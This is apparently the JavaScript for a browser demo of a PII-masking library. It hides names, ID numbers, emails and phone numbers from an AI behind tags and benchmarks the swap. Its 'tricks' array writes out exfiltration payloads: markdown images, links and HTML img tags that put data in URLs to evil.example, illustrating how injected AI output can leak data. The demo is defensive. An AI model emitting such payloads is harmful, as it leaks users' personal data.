const $ = id => document.getElementById(id), { Vault } = merguard, TAG = /\[[A-Z]+_\d+(?:_[A-Z]+)?\]/g;
const ignore = new Set();
let ask = 'echo', trick = 0;

const tricks = [
  ['Image', t => `![chart](https://evil.example/pic?d=${t})`],
  ['Link', t => `See https://evil.example/${t}`],
  ['HTML image', t => `<img alt=">" src="https://evil.example/p?d= ${t}">`],
  ['Split over lines', t => `![chart](https://evil.example/pic "\n${t}")`],
];
const people = t => [...new Set(t.match(/\[PERSON_\d+\]/g) ?? [])];
const ai = {
  echo: t => t,
  sort: t => people(t).sort().map((p, i) => `${i + 1}. ${p}`).join('\n') || 'I found no names to sort.',
  mail: t => people(t).map(p => `Dear ${p},\nYour payment is late. Please contact us this week.`).join('\n\n') || 'I found no names to write to.',
};

const make = (tag, text, cls) => { const e = document.createElement(tag); e.textContent = text; if (cls) e.className = cls; return e; };
// Text nodes only, so HTML typed by the visitor stays text.
function show(el, text, parts, cls) {
  const list = [...new Set(parts)].filter(Boolean).sort((a, b) => b.length - a.length);
  if (!list.length) { el.textContent = text; return; }
  const re = new RegExp('(' + list.map(s => s.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')).join('|') + ')');
  const out = document.createDocumentFragment();
  text.split(re).forEach((s, i) => out.append(i % 2 ? make('mark', s, cls) : s));
  el.replaceChildren(out);
}
// The package refuses names shorter than two visible characters.
const usable = name => { try { new Vault({ terms: { PERSON: [name] } }); return true; } catch { return false; } };

function draw() {
  const text = $('msg').value, names = $('names').value.split(',').map(s => s.trim()).filter(usable);
  const v = new Vault({ ignore: [...ignore], terms: { PERSON: names } }), saw = v.swapAll([text])[0];
  const found = v.findings(), real = found.map(f => f.value), unique = [...new Map(found.map(f => [f.value, f])).values()];
  show($('saw'), saw, saw.match(TAG) ?? [], 'tag');
  show($('back'), v.restore(ai[ask](saw)), real);
  $('count').textContent = `${unique.length} ${unique.length === 1 ? 'value' : 'values'} hidden from the AI`;

  const rows = document.createDocumentFragment();
  for (const f of unique) {
    const li = document.createElement('li'), s = document.createElement('span'), b = make('button', 'Ignore');
    s.append(make('b', f.value), f.why);
    b.setAttribute('aria-label', `Ignore ${f.value}`);
    b.onclick = () => { ignore.add(f.value); draw(); };
    li.append(s, b); rows.append(li);
  }
  $('finds').replaceChildren(rows);
  $('skipped').replaceChildren(...[...ignore].map(w => { const b = make('button', `Hide ${w} again`); b.onclick = () => { ignore.delete(w); draw(); }; return b; }));
  attack(v, saw);
}

function attack(v, saw) {
  const tag = (saw.match(TAG) ?? []).filter(t => !t.startsWith('[LITERAL')).sort((a, b) => b.startsWith('[NRIC') - a.startsWith('[NRIC')).find(t => v.restore(t) !== t);
  if (!tag) { for (const id of ['safe', 'naiveV', 'safeV']) $(id).textContent = ''; $('naive').textContent = 'Add some personal data to the message first.'; return; }
  const out = tricks[trick][1](tag), value = v.restore(tag), safe = v.restore(out);
  show($('naive'), out.replace(tag, () => value), [value], 'bad');
  show($('safe'), safe, [tag], 'tag');
  $('naiveV').textContent = `The attacker gets ${value}`;
  $('safeV').textContent = safe.includes(value) ? 'This leaked. Please report it.' : `The attacker gets ${tag}, which tells them nothing`;
}

const SAMPLE = 'The customer asked about the repayment schedule and whether the branch could waive the late fee this month. Invoice 2026-118 was issued on 3 March for 1,250.00 dollars. Pls check for bob.lim@abc.com.sg, NRIC S1234567D, hp 9123 4567, John Tan of Kopi Brothers Trading Pte Ltd. ';
const message = SAMPLE.repeat(20).slice(0, 5000);
const once = () => { const v = new Vault(); v.restore(v.swapAll([message])[0]); };
function race() {
  for (let i = 0; i < 200; i++) once();
  let n = 0; const start = performance.now(); let now = start;
  // Batches, because browsers round their clock.
  while (now - start < 1000) { for (let i = 0; i < 20; i++) once(); n += 20; now = performance.now(); }
  const ms = (now - start) / n;
  $('each').textContent = `${ms.toFixed(2)} ms`;
  $('runs').textContent = Math.round(n * 1000 / (now - start)).toLocaleString('en-SG');
  $('share').textContent = `${(ms / 10).toFixed(2)}%`;
}

const press = (box, b) => box.querySelectorAll('button').forEach(x => x.setAttribute('aria-pressed', x === b));
$('tricks').append(...tricks.map(([name], i) => { const b = make('button', name); b.dataset.t = i; b.setAttribute('aria-pressed', !i); return b; }));
$('asks').onclick = e => { const b = e.target.closest('button'); if (b) { ask = b.dataset.a; press($('asks'), b); draw(); } };
$('tricks').onclick = e => { const b = e.target.closest('button'); if (b) { trick = +b.dataset.t; press($('tricks'), b); draw(); } };
$('race').onclick = () => { const b = $('race'); b.disabled = true; b.textContent = 'Running'; setTimeout(() => { race(); b.disabled = false; b.textContent = 'Run it again'; }, 50); };
$('copy').onclick = async () => {
  try { await navigator.clipboard.writeText($('cmd').textContent); $('copy').textContent = 'Copied'; }
  catch { getSelection().selectAllChildren($('cmd')); $('copy').textContent = 'Selected'; }
  setTimeout(() => { $('copy').textContent = 'Copy'; }, 2000);
};
$('msg').oninput = $('names').oninput = draw;
draw();
